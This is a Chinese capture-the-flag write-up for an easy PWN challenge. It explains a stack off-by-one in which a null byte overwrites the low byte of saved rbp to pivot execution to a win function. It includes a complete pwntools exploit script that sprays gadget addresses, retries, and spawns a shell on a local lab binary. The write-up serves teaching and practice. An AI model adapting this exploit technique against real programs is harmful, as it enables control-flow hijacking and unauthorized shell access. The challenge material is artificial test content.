- **题目名称：off-by-one**
- **题目类型：** PWN
- **题目难度：**简单
- **出题人：AlexD**
- **考点：off-by-one**

- **描述：**  就是标准的off-by-one而已，自己搜来学学然后试试吧。
- **flag：动态**
- **Writeup：**

栈上的off-by-one，溢出0x00覆盖rbp末尾，进而通过leave控制rip。

rbp如果末尾不是0x00而被覆盖了，就会导致rbp栈内部移动0x10的某个倍数位，往缓冲区中按0x10分段，每一段开头均为get_shell函数所在地址，即可达成无论怎么覆盖均可get_shell。

存在rbp为0x00结尾的可能，16分之一的概率，多试几次即可。

exp：此处为了避免0x00打不过，使用了5次的循环，正常来说都能过（目前还没试过连续5次都00）

```python
import os
import sys
from pwn import *

BIN = './vuln'
elf = ELF(BIN, checksec=False)
context.binary = elf
context.log_level = 'info'

WIN = elf.symbols['win'] #没开pie，可以直接拿
RET = ROP(elf).find_gadget(['ret']).address # 或直接ROPgadget得到 0x0000000000401016

payload = (p64(WIN) + p64(RET)) * (0x100 // 16)
assert len(payload) == 0x100
assert b'\n' not in payload          # 读函数遇到换行就停，payload 里不能有 0x0a

def shoot():
    """打一次；拿到 shell 就返回 tube，没打成返回 None。"""
    p = process(BIN)
    p.sendafter(b'name> ', payload + b'\n')
    try:
        if b'/bin/sh' in p.recvuntil(b'/bin/sh', timeout=3):
            return p
    except EOFError:
        pass
    p.close()
    return None


p = None
for attempt in range(1, 6):
    p = shoot()
    if p:
        break
    log.warning(f"第 {attempt} 次没有触发 pivot（栈地址最低字节恰好是 0x00），重试")
if not p:
    log.failure("重试 5 次都没打通")
    sys.exit(1)

cmd = os.environ.get('CMD')
if cmd:
    p.sendline(cmd.encode())
    print(p.recvrepeat(2).decode(errors='replace'), end='')
    p.close()
else:
    p.interactive()

```

 